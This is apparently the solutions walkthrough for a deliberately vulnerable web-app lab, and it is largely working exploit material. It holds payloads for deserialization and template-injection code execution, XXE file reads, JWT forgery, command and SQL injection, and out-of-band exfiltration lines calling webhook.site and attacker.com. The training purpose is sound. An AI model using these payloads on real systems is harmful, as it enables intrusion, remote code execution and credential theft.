# DevBoard Lab — Solutions

Full step-by-step exploitation walkthroughs for every vulnerability in
the lab. Read this *after* attempting the bugs yourself — these are
spoilers.

All examples assume your proxy is intercepting and you're signed in.
Copy the `token` cookie from `Cookie:` into `Authorization: Bearer …` if
you prefer raw Repeater requests.

> Default credentials: `admin`/`admin123`, `developer`/`dev123`,
> `alice`/`alice123`. Start as `developer` — `admin` already has the
> privileges several attacks aim to obtain.

---

## Index

- [Confirming blind RCE without a shell](#confirming-blind-rce-without-a-shell)
- [[1] Deserialization RCE — `node-serialize`](#1-deserialization-rce--node-serialize)
- [[2] XXE](#2-xxe)
- [[3] Prototype pollution → admin audit export](#3-prototype-pollution--admin-audit-export)
- [[4] SSTI (EJS)](#4-ssti-ejs)
- [[5] JWT algorithm confusion (RS256 → HS256)](#5-jwt-algorithm-confusion-rs256--hs256)
- [[6] Command injection — webhook diagnostics](#6-command-injection--webhook-diagnostics)
- [[7] Mass assignment — `accountTier`](#7-mass-assignment--accounttier)
- [[8] Path traversal — attachments](#8-path-traversal--attachments)
- [[9] Blind time-based SQL injection — advanced search sort](#9-blind-time-based-sql-injection--advanced-search-sort)
- [False positives (do not waste time on these)](#false-positives-do-not-waste-time-on-these)

---

## Confirming blind RCE without a shell

Several of the bugs below (deserialization, SSTI, command injection)
produce no output in the HTTP response. Four ways to confirm a payload
ran:

| Technique | When to use | How |
|---|---|---|
| **Time-based** | First-pass confirmation, zero infrastructure. | Embed `execSync('sleep 8')` in the payload. Watch Repeater's "Done in N ms." |
| **Side-channel via `/static/`** | Local lab, want to read command output. | Write to `/app/public/pwn.txt`, then `GET /static/pwn.txt`. |
| **OOB HTTP** | Real engagement, target on the internet. | Hit `https://webhook.site/<uuid>` from inside the payload. Use Burp Collaborator if you have Pro. |
| **DNS exfil** | Egress firewalls block HTTP. | `require('dns').lookup(output + '.attacker.com', ...)` — Burp Collaborator handles DNS too. |

Example "did it run?" payload for any Node-context RCE on this lab:

```js
require('fs').writeFileSync(
  '/app/public/pwn.txt',
  require('child_process').execSync('id; uname -a')
);
```

Then `curl http://localhost:3000/static/pwn.txt` returns the output.

---

## [1] Deserialization RCE — `node-serialize`

The server's "Backup & Restore" feature calls `node-serialize.unserialize()`
on a user-supplied base64 blob. `node-serialize` evaluates a function
when its serialized form contains the magic prefix `_$$ND_FUNC$$_`;
appending `()` makes the function self-invoke during deserialization.

### Steps

1. Sign in → **Backup & Restore** in the sidebar (or hit
   `GET /api/workspace/export` directly) to see the shape of a real
   blob — a base64 string. Decode it to see `node-serialize` fingerprints:
   dates serialized as `{}`, arrays serialized as numeric-keyed objects.

2. Build the payload. Plaintext to encode (one line, copy exactly):

   ```
   {"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id > /tmp/rce_proof 2>&1; uname -a >> /tmp/rce_proof'); return 1;}()"}
   ```

3. Open Burp **Decoder**. Paste the plaintext, click
   **Encode as → Base64**. You'll get something starting with
   `eyJyY2UiOiJfJCRORF9GVU5DJC...`.

4. In Repeater, send:

   ```http
   POST /api/workspace/import HTTP/1.1
   Host: localhost:3000
   Content-Type: application/json
   Cookie: token=…

   {"blob":"<base64-blob-from-decoder>"}
   ```

   Response: `{"ok":true,"imported":0}` — the `imported:0` is fine. The
   server called `unserialize()` on your blob; the IIFE ran during that
   call.

5. Confirm (without `docker exec`):

   ```
   {"rce":"_$$ND_FUNC$$_function(){require('fs').writeFileSync('/app/public/pwn.txt', require('child_process').execSync('id')); return 1;}()"}
   ```

   Then `GET /static/pwn.txt` returns `uid=0(root) gid=0(root) groups=0(root)`.

### Why it's medium-difficulty

You can't find the library name in `Ctrl+U`. You discover it by
recognizing the anti-pattern — "import workspace from an opaque base64
blob on a Node.js backend" — and trying the well-known `node-serialize`
payload.

---

## [2] XXE

`POST /api/projects/import` parses the body with `libxmljs2` and
`{ noent: true, dtdload: true }` — external entity substitution is
enabled. Looks like a normal "import from Jira/Trello XML" feature.

### Steps

1. Open any project → **Settings** → **Import from XML** to see the
   feature.

2. Send this raw body:

   ```http
   POST /api/projects/import HTTP/1.1
   Host: localhost:3000
   Content-Type: application/xml
   Cookie: token=…

   <?xml version="1.0"?>
   <!DOCTYPE project [
     <!ENTITY x SYSTEM "file:///etc/passwd">
   ]>
   <project>
     <key>XXE1</key>
     <name>&x;</name>
     <description>imported</description>
   </project>
   ```

3. Response includes `project.name` containing the contents of
   `/etc/passwd`. Or visit `/projects/<id>` to see it rendered.

### Other useful URIs

- `file:///etc/hostname` — quick sanity check
- `file:///app/src/keys/jwt-private.pem` — leaks the JWT signing key,
  unlocking the *correct* (non-confusion) version of attack [5]
- `http://169.254.169.254/latest/meta-data/` — cloud SSRF, if you redeploy
  to AWS-like infra

### Out-of-band variant (when error messages don't leak)

If the response truncates large file content, register a Collaborator
URL and use an external parameter entity in a remote DTD to exfiltrate
in chunks. Standard XXE OOB pattern, beyond the scope of this lab's
local file leak.

---

## [3] Prototype pollution → admin audit export

`POST /api/user/settings` deep-merges the body into the user's settings
without an `__proto__` guard. Polluting `Object.prototype.isAdmin = true`
bypasses the gadget check at `GET /api/admin/audit/export`:

```js
function loadPolicy(_userId) {
  const policy = {};      // empty object, but inherits from Object.prototype
  return policy;
}
// ...
if (!policy.isAdmin) return res.status(403).json({ error: 'forbidden' });
```

### Steps

1. Sign in as `developer`. Confirm baseline:

   ```http
   GET /api/admin/audit/export HTTP/1.1
   ```

   → `403 forbidden`.

2. Pollute. Via the UI: **Settings → Preferences**, paste
   `{"__proto__":{"isAdmin":true}}` into the JSON box, click *Save
   preferences*. Or via Repeater:

   ```http
   POST /api/user/settings HTTP/1.1
   Host: localhost:3000
   Content-Type: application/json
   Cookie: token=…

   {"__proto__":{"isAdmin":true}}
   ```

3. Retry the audit export. CSV is returned (`200 OK`).

### Notes

- Pollution persists for the lifetime of the Node process; only
  `docker-compose restart` clears it.
- The bug works because V8's `JSON.parse` treats `__proto__` as a real
  own data property of the parsed object, but the deep-merge code does
  `target[key]` — which uses the standard `__proto__` accessor and so
  walks into `Object.prototype`. Recursion then writes `isAdmin` on
  the global prototype.

---

## [4] SSTI (EJS)

`POST /api/reports/preview` calls `ejs.render(req.body.template, data)`.
The user controls the **template string**, not just the data — so EJS
tags inside the template execute. The placeholder hint in the UI
suggests Mustache-style `{{ }}` but the engine is EJS — load a preset
(weekly/monthly/quarterly) to see the real syntax.

### Steps

1. Open **Reports** → paste this as the *Template*:

   ```
   pwn=<%- process.mainModule.require('child_process').execSync('id').toString() %>
   ```

2. Click **Preview**. Response `rendered` field contains
   `pwn=uid=0(root) gid=0(root) groups=0(root)`.

### Out-of-band variant

For blind use (e.g., if the rendered output is hidden by the caller):

```
<% require('http').get('http://webhook.site/<uuid>?out=' + encodeURIComponent(require('child_process').execSync('id').toString())) %>
```

`<% %>` (no equal) executes but produces no output, so the rendered
HTML looks empty while the OOB hit fires.

---

## [5] JWT algorithm confusion (RS256 → HS256)

The middleware reads `alg` from the (attacker-controlled) token header
and passes it to `jwt.verify(token, publicKey, { algorithms: [alg] })`.
With `alg=HS256`, jsonwebtoken treats the RSA public key as the HMAC
secret. An attacker re-signs an arbitrary payload with `HMAC-SHA256(pem,
…)` and the server accepts it.

### Steps

1. Fetch the public key:

   ```bash
   curl -s http://localhost:3000/.well-known/devboard-pubkey.pem -o pub.pem
   ```

2. Forge a token (PyJWT — reads PEM as raw bytes, byte-perfect):

   ```python
   import jwt
   key = open('pub.pem','rb').read()
   token = jwt.encode(
       {"sub": 1, "username": "admin", "role": "admin"},
       key,
       algorithm="HS256",
   )
   print(token)
   ```

3. Use the forged token:

   ```http
   GET /api/user/me HTTP/1.1
   Host: localhost:3000
   Authorization: Bearer <forged>
   ```

   Response is the admin user object — you're now `admin`.

### Why `jwt.io` is unreliable for this attack

jwt.io's secret textarea normalizes whitespace and line endings; a
single `\r` or stripped trailing `\n` makes the HMAC bytes differ from
what the server reads via `fs.readFileSync`. Use **PyJWT**,
[`jwt_tool.py`](https://github.com/ticarpi/jwt_tool) (`-X k -pk pub.pem`),
or **Burp's JWT Editor** extension — all of them handle the bytes
correctly.

---

## [6] Command injection — webhook diagnostics

`POST /api/projects/:id/diagnostics/ping` passes `host` to
`child_process.exec()`. Before doing so, it validates the input with
`/^[\w.\-]+$/m.test(host)` — which looks airtight but isn't.

The bug is the **`m` flag**. With multiline mode, `^` and `$` match
**per line** rather than the whole string. A value containing `\n`
where each line individually matches the character class **passes**
the regex — and the shell happily treats `\n` as a command separator.

### What does NOT work

```
{"host":"127.0.0.1; id"}         → invalid_host
{"host":"127.0.0.1$(id)"}        → invalid_host
{"host":"127.0.0.1|id"}          → invalid_host
{"host":"127.0.0.1&&id"}         → invalid_host
{"host":"127.0.0.1`id`"}         → invalid_host
```

Every metacharacter the regex's character class excludes is, well,
excluded.

### What does work

```http
POST /api/projects/1/diagnostics/ping HTTP/1.1
Host: localhost:3000
Content-Type: application/json
Cookie: token=…

{"host":"127.0.0.1\nid\nuname -a"}
```

The JSON `\n` is decoded to a real newline. Regex passes (each line
matches independently). `exec` sees `ping -c 1 -W 2 127.0.0.1<LF>id<LF>uname -a`
and runs three commands. Response `output` contains the ping output
followed by `uid=0(root)…` and the kernel string.

### Why scanners miss it

Every commercial scanner I've tested fuzzes the standard
metacharacter list (`;`, `&`, `|`, `` ` ``, `$()`, `||`, `&&`). None
of them inject a literal `\n` *inside* an otherwise-valid hostname.
The regex looks correct on review; the `m` flag is the bug, and only
manual analysis surfaces it.

---

## [7] Mass assignment — `accountTier`

`PATCH /api/user/profile` accepts a nested object and merges
`body.profile` directly into the user model without an attribute
whitelist. Privileged fields like `accountTier` and `role` are not
filtered out.

### Steps

1. Sign in as `developer`. `GET /api/user/me` → `accountTier: "free"`.

2. Submit:

   ```http
   PATCH /api/user/profile HTTP/1.1
   Host: localhost:3000
   Content-Type: application/json
   Cookie: token=…

   {"profile":{"fullName":"Jamie R.","accountTier":"enterprise"}}
   ```

3. `GET /api/user/me` → `accountTier: "enterprise"`.

You can also set `role: "admin"` the same way (try it — it works, and
gives you a *second* path to admin functions distinct from the
prototype-pollution chain). The `accountTier` change is what unlocks
attack [9].

### Why "nested"

A naive whitelist that checks `body.fullName`, `body.bio`, etc., still
gets bypassed if the dev wraps the assignment as `{ profile: ... }`
and forgets to filter inside that sub-object. That's the realistic
pattern here.

---

## [8] Path traversal — attachments

`GET /api/projects/attachments?projectId=…&file=…` does
`fs.readFile(path.join(UPLOADS, projectId, file))`. The `file`
parameter is checked for `..` (correctly rejected). The `projectId`
parameter is **not** validated — so traversal happens via that one.

### Steps

1. Open any project → **Settings** → **Attachments**. Observe the
   manual-download form and the existing files (`README.txt`,
   `runbook.md`). The link template is
   `?projectId=<id>&file=<name>`.

2. Try the obvious: `file=../etc/passwd` → `{"error":"invalid_filename"}`.

3. Move the traversal into `projectId` instead:

   ```http
   GET /api/projects/attachments?projectId=../../etc&file=hostname HTTP/1.1
   Cookie: token=…
   ```

   Response: the container's hostname.

4. Walk further:

   ```
   ?projectId=../..&file=etc/passwd
   ?projectId=../../app/src&file=server.js
   ?projectId=../../app/src/keys&file=jwt-private.pem
   ```

The last one leaks the JWT private key — chain into vuln [5] by signing
a clean RS256 admin token rather than relying on the algorithm
confusion bug.

---

## [9] Blind time-based SQL injection — advanced search sort

The headline finding. Hidden behind a tier gate, with no error
feedback and no UNION-injectable surface.

The query is built as:

```sql
SELECT … FROM Projects
LEFT JOIN Users AS owner ON owner.id = Project.ownerId
WHERE Project.status = $status [AND owner.username = $owner] …
ORDER BY <sortBy> <order>
LIMIT 50
```

`owner`, `status`, `label` are properly parameterized. `sortBy` is
concatenated into the SQL string. The endpoint also requires
`accountTier === 'enterprise'` (chain attack [7] first to unlock it).

### Pre-requisites

1. Get `accountTier=enterprise` via [7]:

   ```http
   PATCH /api/user/profile
   {"profile":{"accountTier":"enterprise"}}
   ```

2. Confirm baseline reachability (~ tens of ms):

   ```
   GET /api/projects/advanced-search?sortBy=name&order=asc
   ```

### Confirm injection on `sortBy`

```
GET /api/projects/advanced-search?sortBy=(CASE+WHEN+1%3D1+THEN+(SELECT+randomblob(50000000))+ELSE+name+END)&order=asc
```

Baseline ≈ 30 ms · injected ≈ 1–2 s. The time delta is the signal —
the server response itself is identical content-wise.

### Extract `admin` password one char at a time

```
GET /api/projects/advanced-search?sortBy=(CASE+WHEN+substr((SELECT+password+FROM+Users+WHERE+username%3D'admin'),1,1)%3D'a'+THEN+(SELECT+randomblob(50000000))+ELSE+name+END)&order=asc
```

- Slow response (≥ 1 s) → that character is the match.
- Fast response (~ 30 ms) → no match, try the next char.

Burp **Intruder**, **Cluster bomb** mode, two payload positions
(position-index 1..N, candidate-char `a-z0-9`), sort the results table
by *Response received* time descending. Top of the list = the password.

### Why scanners miss it

- Endpoint requires `enterprise` tier → 402 on a normal account.
- The injection is on a **sort-column** parameter — most scanners
  fuzz value-like params first and skip ORDER BY columns.
- Errors are caught and returned as a generic `500` — no SQL error
  leakage.
- No UNION column-count to fingerprint, no boolean row-count delta to
  use. Only time-based extraction is viable.

### Other extraction targets

```sql
-- Schema discovery
substr((SELECT group_concat(name) FROM sqlite_master WHERE type='table'),N,1)

-- All columns of Users
substr((SELECT sql FROM sqlite_master WHERE name='Users'),N,1)

-- Anything else
substr((SELECT settings FROM Users WHERE id=1),N,1)
```

---

## False positives (do not waste time on these)

The lab includes three endpoints that pattern-match as vulnerable but
aren't. Knowing where *not* to look is a real pentest skill.

| Endpoint | Looks like | Actually | Why |
|---|---|---|---|
| `GET /api/search?q=…` | Reflected SQL injection (free text → projects/issues filtered by name/description) | Safe | Sequelize parameterizes `Op.like`; the `q` value never enters the SQL string directly. |
| `GET /api/reports/template?name=…` | Local file read / template injection (user-supplied name → filesystem path) | Safe | `name` is checked against a hard whitelist (`weekly\|monthly\|quarterly`) before any `fs.readFile`. Anything else → 404. |
| `GET /auth/return?to=…` | Open redirect (login return-URL pattern) | Safe | Only relative paths starting with `/` (and not `//`) or same-host absolute URLs are accepted. Cross-host → silent fall-through to `/`. |

Don't burn time on these — they're set traps. The lab's nine real
vulnerabilities are the table above this section.
